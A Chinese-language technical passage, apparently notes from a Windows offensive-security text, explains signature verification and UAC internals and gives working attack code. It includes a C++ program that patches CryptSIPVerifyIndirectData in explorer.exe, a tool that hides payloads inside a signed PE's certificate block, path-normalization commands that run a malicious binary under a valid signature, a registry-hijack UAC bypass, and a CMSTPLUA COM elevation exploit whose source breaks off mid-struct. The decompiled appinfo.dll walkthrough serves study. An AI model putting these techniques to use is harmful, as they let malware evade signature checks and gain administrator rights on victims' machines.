受数位签名的执行程式档案透过`CryptSIPGetSignedDataMsg`提取出签名讯息（即Security Directory指向的那块WIN_CERTIFICATE完整结构内容）之后，便能以`CryptSIPVerifyIndirectData`进行校验其签名讯息有效性。若其数位签名对当前程式档案内容仍有效将返回TRUE，反之FALSE。本小节目标为伪造`CryptSIPVerifyIndirectData`，任何呼叫该函数进行签名有效性确认时都回应TRUE。

```c++
#include <windows.h>
#include <stdio.h>
#include <psapi.h>
#pragma comment(lib, "psapi.lib")
#pragma warning(disable:4996)
bool patchedDone = false;
char tmpModName[MAX_PATH], * pfnCryptVerifyData;
/* 32bit mode
 *     +0x00 - 48       - dec eax
 *     +0x01 - 31 C0    - xor eax, eax
 *     +0x03 - FE C0    - inc  al
 *     +0x05 - C3       - ret
 * 64bit mode
 *     +0x00 - 48 31 C0 - xor rax, rax
 *     +0x03 - FE C0    - inc al
 *     +0x05 - C3       - ret
 */
char x96payload[] = { "\x48\x31\xC0\xFE\xC0\xC3" };
int main() {
    pfnCryptVerifyData = (PCHAR)GetProcAddress(LoadLibraryA("Crypt32"), "CryptSIPVerifyIndirectData");
    EnumWindows([](HWND hWnd, LPARAM lParam) -> BOOL {
        DWORD processId = NULL;
        GetWindowThreadProcessId(hWnd, &processId);
        if (HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, processId)) {
            GetModuleFileNameExA(hProc, NULL, tmpModName, sizeof(tmpModName));
            if (!stricmp(tmpModName, "C:\\Windows\\explorer.exe"))
                patchedDone |= WriteProcessMemory(hProc, pfnCryptVerifyData, x96payload, sizeof(x96payload), NULL);
        };
        return true;
    }, 0);
    puts(patchedDone ? "[+] Sign Verify Patch for Explorer.exe Done." : "[!] Explorer.exe Alive yet?");
    return 0;
};
```

本程序运行后将explorer.exe的`CryptSIPVerifyIndirectData`进行patch，直接返回TRUE，然后从explorer.exe文件属性中校验签名，发现签名正常。

### 签名扩展攻击

上个小节只是欺骗，本小节尝试从计算流程中找缺陷来绕过签名验证。

在杂凑计算流程中避开有：会因为植入签名讯息而异动的Checksum校验和、用于事后填写用的Secruity Directoy栏位、与签名讯息块本身结构。由于签名讯息本身不能被作为指纹杂凑计算流程的范畴、而受签名且其签署有效的程式档案又被Windows信任体系（如防毒厂商或系统自带白名单防护）视为安全无误的资料。于是选择在签名讯息块中藏匿任何恶意档案或资料，又不破坏签名有效性。

```c++
#include <fstream>
#include <windows.h>
#include <WinTrust.h>
#pragma warning(disable : 4996)
PBYTE MapFileToMemory(LPCSTR filename, LONGLONG& filelen) {
    FILE *fileptr;
    PBYTE buffer;
    fileptr = fopen(filename, "rb"); // Open the file in binary mode
    fseek(fileptr, 0, SEEK_END);     // Jump to the end of the file
    filelen = ftell(fileptr);         // Get the current byte offset in the file
    rewind(fileptr);                 // Jump back to the beginning of the file
    buffer = (PBYTE)malloc((filelen + 1) * sizeof(char)); // Enough memory for file + \0
    fread(buffer, filelen, 1, fileptr);                       // Read in the entire file
    fclose(fileptr);                                       // Close the file
    return buffer;
};
int main(int argc, char** argv) {
    if (argc != 4) {
        PCHAR fileName = strrchr(argv[0], '\\') ? strrchr(argv[0], '\\') + 1 : argv[0];
        printf("usage: %s [path/to/signed_pe] [file/to/append] [path/to/output]\n", fileName); //具数位签名的程式档案 欲藏匿的资料档案 输出程式档案
        return 0;
    };
    // read signed pe file & payload
    LONGLONG signedPeDataLen = 0, payloadSize = 0;
    PBYTE signedPeData = MapFileToMemory(argv[1], signedPeDataLen), payloadData = MapFileToMemory(argv[2], payloadSize);
    // prepare space for output pe file.
    PBYTE outputPeData = new BYTE[signedPeDataLen + payloadSize];
    memcpy(outputPeData, signedPeData, signedPeDataLen);
    PIMAGE_NT_HEADERS ntHdr = (PIMAGE_NT_HEADERS)(&outputPeData[((PIMAGE_DOS_HEADER)(outputPeData))->e_lfanew]);
    PIMAGE_DATA_DIRECTORY certInfo = &ntHdr->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY];
    // append payload into certificate
    LPWIN_CERTIFICATE certData = (LPWIN_CERTIFICATE)(&outputPeData[certInfo->VirtualAddress]);
    memcpy(&PCHAR(certData)[certData->dwLength], payloadData, payloadSize);
    certInfo->Size = (certData->dwLength += payloadSize);
    // flush pe data back to file
    fwrite(outputPeData, 1, signedPeDataLen + payloadSize, fopen(argv[3], "wb"));
    puts("done.");
    return 0;
};
```

### 路径正规化滥用攻击

DOS路径2.0路径正规化流程为：确认传入路径为下列哪种类型；将路径中所有斜杠取代为反斜杠；若有多个反斜杠则收叠成一个；若有当前目录“.”则移除，有上层目录“..”则移除上层目录名；最后一个资源为路径分隔符反斜杠则代表一个目录，并保留；若末端不是路径分隔符、空白字元或点字元则移除。

任何透过Windows API取得的路径必定经过上述路径正规化步骤，若传入路径用前缀“\\?\”则上述步骤直接被跳过。第一点是因为NTFS和FAT等文件系统支持“foo.”等文件名，但标准Windows路径不合法，需要访问这类档案时使用；Windows XP~8的路径长度最长不超过MAX_PATH即260字元，但Windows 10中支持32767字元，用该前缀绕过传统的路径长度检测。

Windows API内部呼叫`ntdll!RtlDetermineDosPathNameType_U`将传入路径归类下列类型其中一种：

| 类型 | 含义 | 举例 |
| --- | --- | --- |
| RtlPathTypeRooted | 根目录作为当工作目录磁碟槽下的相对路径 | \Windows |
| RtlPathTypeDriveRelative | 磁碟槽相对路径 | C:Windows |
| RtlPathTypeRootLocalDevice | 本地根设备路径 | \\?\C:\Windows\explorer.exe |
| RtlPathTypeLocalDevice | 本地设备路径 | \\.\C:\Windows\explorer.exe |
| RtlPathTypeUncAbsolute | UNC相对路径 | \\127.0.0.0\C$\Windows\explorer.exe |
| RtlPathTypeDriveAbsolute | 典型绝对路径 | C:\Windows\explorer.exe |
| RtlPathTypeRelative | 典型相对路径 | bin\ |

例如：

```bash
cd C:\tmp
mkdir \dir_a #新建的是C:\dir_a\
mdkir dir_b\ #新建的是C:\tmp\dir_b\

cd C:\tmp
mkdir \??\C:\tmp..
mkdir C:\tmp\kami
mdkir \??\C:\tmp..\malicious
explorer.exe C:\tmp..\ #实际弹出C:\tmp\
#例如此时将具有数位签名的程式放在C:\tmp\下，把恶意程式放在C:\tmp..\下，两个名字都为GoogleUpdate.exe
wmic process call create C:\tmp..\GoogleUpdate.exe #实际运行恶意程式，但数位签名是正常的

cd "...." #还是当前目录
cd "\. .. ..." #上层目录
cd C:\tmp
cd C:hello #被判定为RtlPathTypeDriveRelative 解析到C:\tmp\hello目录

"\\127.0.0.1\C$\Windows\System32\cmd" /c whoami
"\\localhost\C$\Windows\System32\cmd" /c whoami
wmic process call create "\\?\UNC\127.0.0.1\C$\windows\system32\cmd.exe /c whoami && pause"
wmic process call create "\\?\UNC\::1\C$\windows\system32\cmd.exe /c whoami && pause"
\\.\GLOBAL\UNC\::1\C$\Windows\System32\cmd /c whoami
\\.\GLOBALROOT\Device\Mup\::1\c$\Windows\System32\cmd /c whoami
echo xxx>\\.\GLOBALROOT\Device\NULL & ls
wmic process call create "\\.\GLOBALROOT\GLOBAL??\UNC\::1\c$\Windows\System32\cmd /c echo xxx $pause"

#WinObj中\GLOBAL??下能看到很多符号链接 如下
echo aaa>\\.\NUL #位桶
"\\.\$data<>\ \..\..\C:\Windows\System32\cmd" /c whoami
"\\.\C:\msgbox.exe\A\B\..\..\..\..\C:\Windows\System32\cmd" /c whoami
"\\.\Z:\X:\Y:\../../../\UNC\::1/////\\\\\C$\Windows\System32\cmd" /c whoami
```

WinObj中符号连结的顶层目录下有些常用子目录：

| 子目录 | 含义 |
| --- | --- |
| Driver | 已挂载驱动档案 |
| Device | 全域设备，如TCP/UDP设备、NULL设备、UNC路径使用的Mup设备 |
| GLOBAL?? | 全域符号连结，遇到前缀“\\.\”时使用 |
| KnownDlls | 已知DLL模组，不按照DLL搜索顺序进行搜索，避免DLL劫持 |

在这个情况下，可以欺骗：

```bash
type 恶意.exe > "\\?\C:\tmp\正常.exe " #注意最后这个空格
```

对“正常.exe ”进行签名校验时实际抓的是“正常.exe”，此时签名通过。

## UAC防护逆向工程至本地提权

### 入门

UAC防护服务名为Application Information，可以看到命令行如下，意思是将appinfo.dll托管在svchost.exe高权限服务，独立为一个进行运作。当出现UAC授权的GUI界面时，用Process Explorer可以看到svchost.exe下出现了consent.exe，即UAC授权GUI界面。

```bash
C:\Windows\system32\svchost.exe -k netsvcs -p
```

每次低权程式档案撞见为特权提升进程时，且请求被允许时，UAC特权服务以高权孵化出低权程式档案进程。这代表UAC特权服务有回调函数`appinfo!RAiLaunchAdminProcess`负责接收请求、验证、生成进程和分放权限。

```c++
struct APP_PROCESS_INFORMATION{
    unsigned __int3264 ProcessHandle;
    unsigned __int3264 ThreadHandle;
    long ProcessId;
    long ThreadId;
};
long RAiLaunchAdminProcess(
    handle_t hBinding, //RPC通道句柄
    [in][unique][string] wchar_t* ExecuteablePath, //低权程式路径
    [in][unique][string] wchar_t* CommandLine, //命令参数
    [in] long StartFlags,
    [in] long CreateFlags, //CreateProcessAsUser的dwCreateFlags参数
    [in][string] wchar_t* CurrentDirectory, //预设工作目录
    [in][string] wchar_t* WindowStation, //若有视窗界面 应被配置于哪个工作站
    [in] struct APP_STARTUP_INFO* StartupInfo, //视窗起始坐标、大小、最大最小或隐藏介面
    [in] unsigned __int3264 hWnd,
    [in] long Timout,
    [out] struct APP_PROCESS_INFORMATION* ProcessInformation, //返回子进程信息 有进程线程识别码、控制码等
    [out] long* ElevationType
);
```

在`RAiLaunchAdminProcess`中调用的`RAiLaunchProcessWithIdentity`中，有：

```c++
v44 = I_RpcBindingInqLocalClientPID(Binding, &Pid); //通过Binding取得发起此RPC请求的父进程的进程ID
if ( !v44 ) {
  ClientId.UniqueProcess = (HANDLE)Pid;
  ObjectAttributes.Length = 48;
  memset(&ObjectAttributes.RootDirectory, 0, 20);
  *(_OWORD *)&ObjectAttributes.SecurityDescriptor = 0LL;
  v45 = NtOpenProcess(&ProcessHandle, 0x1004C0u, &ObjectAttributes, &ClientId); //尝试读取父进程来确认是否存活 已死亡则无需后续认证流程与生成子进程
  if ( v45 < 0 )
    v44 = RtlNtStatusToDosErrorNoTeb(v45);
  else {
```

在`RAiLaunchAdminProcess`中还有：

```c++
hObject = CreateFileW(v41, 0xA0000000, 5u, 0LL, 3u, 0x80u, 0LL); //以可读可执行方式向内核请求子进程档案控制码
if ( hObject == (HANDLE)-1LL ) {
  LastError = GetLastError();
  v16 = token;
  Reply = LastError;
  if ( LastError != 1920 && LastError != 5 || !(unsigned __int8)IsLoadAppExecutionAliasInfoExPresent() || (v99 = 0, AppExecutionAliasPath = GetAppExecutionAliasPath(v41, v16, 0LL, &v99), WIN32_FROM_HRESULT(AppExecutionAliasPath) != 122) ) {
LABEL_105:
```

还有：

```c++
Reply = CheckElevation(v64, &v120, 0LL, &v107, &v97); //v107为1表示不要通知 2为应用程式尝试变更时通知 选项如控制面板中设置一样
if ( !Reply ) {
  v65 = v63;
  if ( v26 )
    v65 = v26;
  Reply = AiCheckSecureApplicationDirectory(v65, &v99);
  if ( Reply ) {
    RpcRevertToSelf();
```

Windows 7的UAC防护加入了“UAC信任授权双重认证机制”，若两段认证“认证A”和“认证B”皆通过，在consent.exe被唤起后不弹出UAC介面程式询问使用者是否授权，并自动同意该次提升进程创建请求。

认证A阶段时，函数`AiCheckSecureApplicationDirectory`中认证子进程路径是否从可信路径发起的。

```c++
  v2 = 0;
  *a2 = 0;
  v5 = 0;
  UnicodeString = 0LL;
  v6 = 0LL;
  memset(&RelativeName, 0, sizeof(RelativeName));
  LongPathNameW = GetLongPathNameW(lpszShortPath, 0LL, 0); //计算该路径字串长度
  v8 = LongPathNameW;
  if ( !LongPathNameW )
    goto LABEL_2;
  v11 = (WCHAR *)LocalAlloc(0x40u, 2LL * LongPathNameW); //申请一块对应长度的wchar_t字串空间
  v6 = v11;
  if ( !v11 ) {
    LocalFree(0LL);
    RtlReleaseRelativeName(&RelativeName);
    v5 = 8;
    goto LABEL_7;
  }
  if ( !GetLongPathNameW(lpszShortPath, v11, v8) ) { //将子进程路径储存入该字串空间
LABEL_2:
    LastError = GetLastError();
LABEL_3:
    v5 = LastError;
    goto LABEL_4;
  }
  v12 = ((__int64 (__fastcall *)(WCHAR *, struct _UNICODE_STRING *, _QWORD, _RTL_RELATIVE_NAME_U *))RtlDosPathNameToRelativeNtPathName_U_WithStatus)(v6,&UnicodeString,0LL,&RelativeName); //将长档名绝对路径转译为NT Path 后继路径比对都基于该转换结果 例如L"C:\a.exe"转为L"\??\C:\a.exe"
  if ( v12 < 0 ) {
```

在接下来的这个函数中，比对路径开头是否符合白名单内的系统路径，如\??\C:\Windows、\??\C:\Program Files\或\??\C:\Program Files(x86)\且不在黑名单目录内，黑名单目录通常为小算盘、Windows Edge等系统额外特色小工具的目录。若从C:\Windows\开头的绝对路径发起，则trustedFlag设为0x2000。此外还以C:\Windows\System32、C:\Windows\SysWOW64、C:\Windows\ehome、C:\Windows\Adam或C:\Windows\ImmersizeControlPanel开头的，设为0x4000。后续`AipMatchesOriginalFileName`将程式做档案映射到记忆体中，确认其PE程式档案资源档中version.txt记录着编译时档案名称是否与当前子进程档名相符，来避免档案替换的劫持手段。

```c++
void __fastcall AipCheckSecureWindowsDirectory(struct _UNICODE_STRING *a1, unsigned int *a2) {
  unsigned int v2; // esi
  unsigned int v3; // ebx
  unsigned int v6; // ebx
  unsigned int i; // ebx
  unsigned __int8 v8; // al
  int v9; // ecx
  v2 = 0;
  v3 = 0;
  while ( !RtlPrefixUnicodeString((PCUNICODE_STRING)&g_ExcludedWinDir + v3, a1, 1u) )
    if ( ++v3 >= 0x20 ) {
      if ( v3 == 32 ) {
        *a2 |= 0x2000u; //trustedFlag 第一层信任：可参考的信任但无法完全信任的值0x2000
        v6 = 0;
        while ( !RtlPrefixUnicodeString((PCUNICODE_STRING)&g_IncludedWinDir + v6, a1, 1u) )
          if ( ++v6 >= 5 ) {
            if ( v6 == 5 && wcschr(&a1->Buffer[(unsigned __int64)(unsigned __int16)word_180040FE8 >> 1], '\\') )
              return;
            break;
          }
        *a2 |= 0x4000u;
        for ( i = 0; i < 2; ++i )
          if ( RtlEqualUnicodeString((PCUNICODE_STRING)&g_IncludedXmtExe + i, a1, 1u) ) {
            v8 = AipMatchesOriginalFileName(a1);
            v9 = *a2;
            if ( v8 ) {
              *a2 = v9 | 0x800000; //0x400000、0x800000或0x200000标志是通过后记第二层自动提升验证的重要标记
LABEL_22: //当位于System32和SysWow64时赋值0x200000
              *a2 |= 0x200000u;
              return;
            }
            *a2 = v9 | 0x400000;
          }
        if ( i != 2 )
          goto LABEL_22;
        while ( !RtlPrefixUnicodeString((PCUNICODE_STRING)&g_IncludedSysDir + v2, a1, 1u) )
          if ( ++v2 >= 2 ) {
            if ( v2 == 2 )
              return;
            break;
          }
        if ( !wcschr(&a1->Buffer[(unsigned __int64)*((unsigned __int16 *)&g_IncludedSysDir + 8 * v2) >> 1], '\\') )
          goto LABEL_22;
      }
      return;
    }
}
```

若程式路径开头在Program Files则进一步呼叫`AipCheckSecurePFDirectory`来比对目录是否在Windwos Defender、Journal、Media Player或Multipoint Server中。

```c++
void __fastcall AipCheckSecurePFDirectory(PCUNICODE_STRING String2, unsigned int *a2) {
  unsigned int v3; // ebx
  *a2 |= 0x2000u;
  v3 = 0;
  do {
    if ( RtlPrefixUnicodeString((PCUNICODE_STRING)&g_IncludedPF + v3, String2, 1u) )
      break;
    if ( ++v3 == 8 )
      return;
  }
  while ( v3 < 8 );
  *a2 |= 0x4000u; //若是则trustedFlag设为0x2000|0x4000 指隶属Windows的外部应用服务 即Program Files下的客制化安装程序
}
```

在`RAiLaunchAdminProcess`中有：

```c++
AiIsEXESafeToAutoApprove(v66, hObject, v63, &v99, &v128);
v67 = RpcRevertToSelf();
v15 = v99;
if ( v67 ) {
  Reply = v67;
  goto LABEL_165;
}
if ( (v120 & 8) != 0 ) {
  v15 = v99 | 0x1000;
  v99 |= 0x1000u;
}
if ( (v120 & 4) != 0 ) {
  v15 |= 2u;
  v99 = v15;
```

`AiIsEXESafeToAutoApprove`即为整体UAC提权自动提升的重点验证，如果之前验证A中trustedFlag未大于0x200000，则直接离开该函数：

```c++
  if ( (v13 & 0x200000) != 0 )
    goto LABEL_6;
  v14 = WPP_GLOBAL_Control;
  if ( WPP_GLOBAL_Control == (_UNKNOWN *)&WPP_GLOBAL_Control )
    goto LABEL_5;
  if ( (*((_BYTE *)WPP_GLOBAL_Control + 28) & 1) != 0 ) {
    v31 = 11LL;
LABEL_46:
```

接下来：

```c++
LABEL_6:
    v16 = wcsrchr(a1, '\\'); //拿出当前程式档案名称
    if ( v16 )
      v17 = v16 + 1;
    else
      v17 = a1;
    LOBYTE(v40) = 0;
    v41[2] = 0LL;
    pActCtx.lpResourceName = (LPCWSTR)1;
    pActCtx.cbSize = 56;
    pActCtx.lpSource = a1;
    pActCtx.dwFlags = 8;
    *(_OWORD *)&pActCtx.wProcessorArchitecture = 0LL;
    *(_OWORD *)&pActCtx.lpApplicationName = 0LL;
    FileMappingW = CreateFileMappingW(v7, 0LL, 0x11000002u, 0, 0, 0LL); //将子进程程式静态内容从磁碟槽上档案映射进来
    if ( FileMappingW ) {
      v19 = (HMODULE)MapViewOfFile(FileMappingW, 4u, 0, 0, 0LL);
      v20 = v19;
      if ( v19 ) {
        pActCtx.dwFlags |= 0x80u;
        pActCtx.hModule = v19;
        v47[1] = 1LL;
        v47[0] = 24LL;
        v47[2] = 0LL;
        v41[1] = 0LL;
        if ( (int)LdrResSearchResource(v19, v47, 3LL) >= 0 ) {
          v21 = CreateActCtxW(&pActCtx);
          hActCtx = v21;
          if ( v21 != (HANDLE)-1LL  ){
            if ( QueryActCtxSettingsW(0, v21, 0LL, L"autoElevate", pvBuffer, 8uLL, 0LL) ) { //确认静态程式内容中咨询清单manifest.xml是否将autoElevate键值设为true表示程式自身欲求Auto Elevation特权提升 没有则离开后继认证授权
              v32 = (unsigned __int8)v40;
              if ( ((pvBuffer[0] - 84) & 0xFFDF) == 0 )
                v32 = 1;
              v40 = v32;
            }
            ReleaseActCtx(hActCtx);
          }
        }
//...
    if ( !bsearch(v17, &g_lpAutoApproveEXEList, 0xAuLL, 8uLL, AipCompareEXE) ) { //若子进程未有Auto Elevation请求 但档案名称为白名单清单中一项 则也被视为需要自动特权提升的程式
LABEL_38:
      v9 = L"NULL";
      goto LABEL_39;
    }
    if ( !AipIsValidAutoApprovalEXE(v7, a1) ) { //验证微软数位签章、且签章效力仍有效状态 则通过认证B
      *a4 |= 0x400000u;
      goto LABEL_38;
    }
```

在`AipIsValidAutoApprovalEXE`中有：

```c++
bool __fastcall AipIsValidAutoApprovalEXE(void *a1, const unsigned __int16 *a2) {
  char v4; // di
  struct _UNICODE_STRING DestinationString; // [rsp+30h] [rbp-78h] BYREF
  int v7; // [rsp+40h] [rbp-68h] BYREF
  _DWORD v8[23]; // [rsp+44h] [rbp-64h] BYREF
  v4 = 0;
  memset_0(v8, 0, 0x54uLL);
  v7 = 88;
  if ( (int)WTGetSignatureInfo(a2, a1, 6146LL, &v7, 0LL, 0LL) >= 0 && (unsigned int)(v8[0] - 5) <= 1 && v8[20] ) { //验证子进程数位签名是否有效 wintrust.dll
    RtlInitUnicodeString(&DestinationString, a2);
    return AipMatchesOriginalFileName(&DestinationString); //验证当前子程序档案名与编译阶段相同 未被修改
  }
  return v4;
}
```

### UAC介面程式 ConsentUI

通过认证后用`AiLaunchConsentUI`唤起consent.exe，并将trustedFlag传给后者。

```c++
v29 = AiLaunchConsentUI((__int64)v22, v51, a6, v50, v37, v28, v39, a8, &ExistingTokenHandle);
v30 = ExistingTokenHandle;
v17 = v29;
if ( !v29 )
{
  if ( !ExistingTokenHandle )
  {
    if ( (v28 & 0x10) == 0 )
    {
      v17 = 1223;
```

在`AiLaunchConsentUI`中有：

```c++
  ExitCode = SessionLock;
  if ( !SessionLock ) {
    ExitCode = AiLaunchProcess(0LL,v11,0LL,0x1000080u,0LL,Buffer,0x400u,0LL,v52,0LL,a5,0LL,0,0LL,0LL,0LL,&hObject); //暂停状态
    SessionLock = ExitCode;
    if ( !ExitCode ) {
      ExitCode = AipVerifyConsent(hObject.hProcess); //确认consent.exe未被劫持
      SessionLock = ExitCode;
      if ( !ExitCode ) {
        ResumeThread(hObject.hThread); //唤醒UAC介面程式 接下来等待进程执行结束
        ExitCode = WaitForSingleObject(hObject.hProcess, dwMilliseconds); //退出原因 0为确认 0x4C7为否决
        SessionLock = ExitCode;
        if ( !ExitCode ) {
          if ( GetExitCodeProcess(hObject.hProcess, &ExitCode) ) {
            SessionLock = ExitCode;
            if ( ExitCode ) {
              v36 = Handle;
              if ( !Handle )
                goto LABEL_3;
              goto LABEL_64;
            }
            v38 = Handle;
            if ( pcbData && Handle ) {
              v39 = AipMarkAutoApprovedToken(Handle);
              if ( v39 < 0 ) {
                v40 = RtlNtStatusToDosErrorNoTeb(v39);
                v36 = Handle;
                ExitCode = v40;
LABEL_64:
                NtClose(v36);
                SessionLock = ExitCode;
                Handle = 0LL;
                goto LABEL_3;
              }
              SessionLock = ExitCode;
              v38 = Handle;
            }
            *v9 = v38;
          }
          else {
            SessionLock = GetLastError();
            ExitCode = SessionLock;
          }
        }
      }
    }
  }
```

在`AipVerifyConsent`中，有：

```c++
    InformationProcess = NtReadVirtualMemory(hProcess, BaseAddress, Buffer, 0x7D0uLL, (PSIZE_T)ReturnLength); //将当前暂停的consent.exe程式内容取出
    if ( InformationProcess < 0 )
      goto LABEL_22;
    v3 = LocalAlloc(0, 0x1000uLL);
    if ( !v3 ) {
      LastError = 8;
      goto LABEL_16;
    }
    InformationProcess = NtReadVirtualMemory(hProcess, v15, v3, 0x1000uLL, (PSIZE_T)ReturnLength);
    if ( InformationProcess < 0 || (InformationProcess = RtlImageNtHeaderEx(0, v3, *(ULONGLONG *)ReturnLength, &NtHeader), InformationProcess < 0) )
LABEL_22:
      LastError = RtlNtStatusToDosErrorNoTeb(InformationProcess);
    else {
      if ( NtHeader->OptionalHeader.Magic != 523 /*是否为x64进程*/|| (unsigned __int64)NtHeader->OptionalHeader.SizeOfHeaders > *(_QWORD *)ReturnLength || SLOBYTE(NtHeader->OptionalHeader.DllCharacteristics) >= 0 )
        goto LABEL_15;
      v5 = (char *)&NtHeader->OptionalHeader + NtHeader->FileHeader.SizeOfOptionalHeader;
      v6 = v5 - (_BYTE *)v3;
      for ( i = 0; i < NtHeader->FileHeader.NumberOfSections; ++i ) {
        if ( v6 > *(_QWORD *)ReturnLength - 40LL )
          goto LABEL_15;
        if ( *(_QWORD *)v5 == 'tnesnoc' ) //找consent段
          break;
        v5 += 40;
        v6 += 40LL;
      }
      if ( i == NtHeader->FileHeader.NumberOfSections || *((_DWORD *)v5 + 2) != 98 )
        goto LABEL_15;
      memset_0(Buf1, 0, 0x62uLL);
      if ( !ReadProcessMemory(hProcess, (char *)v15 + *((unsigned int *)v5 + 3), Buf1, 0x62uLL, 0LL) ) {
        LastError = GetLastError();
        goto LABEL_16;
      }
      if ( memcmp_0(Buf1, L"Microsoft Windows (c) 2009 Microsoft Corporation", 0x62uLL) ) //consent区段是否为该局微软文字标记
LABEL_15:
        LastError = 577;
    }
  }
LABEL_16:
  LocalFree(v3);
  return LastError;
}
```

再回到`AiLaunchConsentUI`的尾部，有：

```c++
LABEL_3:
  if ( hObject.hThread ) {
    CloseHandle(hObject.hThread);
    SessionLock = ExitCode;
  }
  hProcess = hObject.hProcess;
  if ( hObject.hProcess ) {
    if ( SessionLock && SessionLock != 1067 ) {
      TerminateProcess(hObject.hProcess, SessionLock);
      hProcess = hObject.hProcess;
    }
    CloseHandle(hProcess);
    SessionLock = ExitCode;
  }
  if ( v11 ) {
    NtClose(v11);
    SessionLock = ExitCode;
  }
  if ( SessionLock == 0x102 || SessionLock == 0x42B )
    return 0x4C7LL; //被拒绝
  else
    return SessionLock; //同意授权 为0
}
```

然后在`AiLaunchProcess`内部用`CreateProcessAsUserW`将子进程路径以高权服务身份创建：

```c++
lpCurrentDirectory = v34;
v58 = lpApplicationName;
if ( !CreateProcessAsUserW(hToken,lpApplicationName,lpCommandLine,0LL,0LL,0,a7 | 0x80004,Environment,lpCurrentDirectory,&StartupInfo,&hObject) )
  ShouldElevateUIAApplication = GetLastError();
RevertToSelf();
if ( !ShouldElevateUIAApplication ) {
  si128 = _mm_load_si128((const __m128i *)&_xmm_ffffffffffffffffffffffffffffffff);
```

综上所述，UAC设计的自动特权提升条件有：执行程式自身配置为Auto Elevation、程式档案具有有效数位签名、从可信任的系统目录被执行起来。

### 不当注册表配置引发的特权劫持提权

系统还原工具sdclt.exe启动时尝试盲搜注册表，最终读取低权注册键值HKCU\Software\Microsoft\WIndows\CurrentVersion\App Paths\control.exe上储存的文字形式命令字符串：

```bash
"C:\Windows\System32\control.exe" /name Microsoft.BackupAndRestoreCenter
```

接着以特权提升方式唤醒高权的系统控制面板并切换至系统还原配置画面给使用者观看。

其中HKEY_CURRENT_USER注册键值为任何不具特权提升的低权程式皆可写入的注册项目，修改注册表值后可获得特权提升的其他进程。

### Elevated COM Object UAC Bypass

Windows 10上无法稳定利用，略。

### CMSTP任意特权提升执行

网路装置连线配置工具cmstp.exe在安装连线配置档案过程中呼叫COM Interface执行文字形式命令字串，只要呼叫此接口便得以特权提升状态执行ShellExecute函数。这节为x86工程。

```c++
// $g++ masqueradePEB.cpp -lole32 -loleaut32 && a
#include <iostream>
#include <Shobjidl.h>
#include <winternl.h>
#include <windows.h>
using namespace std;
typedef interface ICMLuaUtil ICMLuaUtil;
typedef struct ICMLuaUtilVtbl {
    BEGIN_INTERFACE
    HRESULT(STDMETHODCALLTYPE *QueryInterface)(__RPC__in ICMLuaUtil *This,__RPC__in REFIID riid,_COM_Outptr_ void **ppvObject);
    ULONG(STDMETHODCALLTYPE *AddRef)(__RPC__in ICMLuaUtil *This);
    ULONG(STDMETHODCALLTYPE *Release)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method1)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method2)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method3)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method4)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method5)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method6)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *ShellExec)(__RPC__in ICMLuaUtil *This,_In_ const wchar_t *lpFile,_In_opt_ const wchar_t *lpParameters,_In_opt_ const wchar_t *lpDirectory,_In_ ULONG fMask,_In_ ULONG nShow);
    HRESULT(STDMETHODCALLTYPE *SetRegistryStringValue)(__RPC__in ICMLuaUtil *This,_In_ HKEY hKey,_In_opt_ LPCTSTR lpSubKey,_In_opt_ LPCTSTR lpValueName,_In_ LPCTSTR lpValueString);
    HRESULT(STDMETHODCALLTYPE *Method9)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method10)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method11)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method12)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method13)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method14)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method15)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method16)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method17)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method18)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method19)(__RPC__in ICMLuaUtil *This);
    HRESULT(STDMETHODCALLTYPE *Method20)(__RPC__in ICMLuaUtil *This);
    END_INTERFACE
} * PICMLuaUtilVtbl;
interface ICMLuaUtil { CONST_VTBL struct ICMLuaUtilVtbl *lpVtbl; };
HRESULT fn_call_CMSTPLUA_shellexecute(){
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED | COINIT_DISABLE_OLE1DDE);
    ICMLuaUtil *CMLuaUtil = NULL;
    IID xIID_ICMLuaUtil;
    LPCWSTR lpIID = L"{6EDD6D74-C007-4E75-B76A-E5740995E24C}";
    IIDFromString(lpIID, &xIID_ICMLuaUtil);
    BIND_OPTS3 bop;
    ZeroMemory(&bop, sizeof(bop));
    if (!SUCCEEDED(hr))
        return hr;
    bop.cbStruct = sizeof(bop);
    bop.dwClassContext = CLSCTX_LOCAL_SERVER;
    hr = CoGetObject(L"Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}", (BIND_OPTS *)&bop, xIID_ICMLuaUtil, (VOID **)&CMLuaUtil);
    if (hr != S_OK)
        return hr;
    hr = CMLuaUtil->lpVtbl->ShellExec(CMLuaUtil, L"cmd.exe", L"/k \"echo exploit done.", NULL, SEE_MASK_DEFAULT, SW_SHOW); //要执行的命令
    if (CMLuaUtil != NULL)
        CMLuaUtil->lpVtbl->Release(CMLuaUtil);
    return hr;
}；
typedef struct _UNICODE_STRING32{
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING32, *PUNICODE_STRING32;
struct mPEB32{
    UCHAR InheritedAddressSpace;
    UCHAR ReadImageFileExecOptions;
    UCHAR BeingDebugged;
    UCHAR BitField;
    ULONG Mutant;
    ULONG ImageBaseAddress;
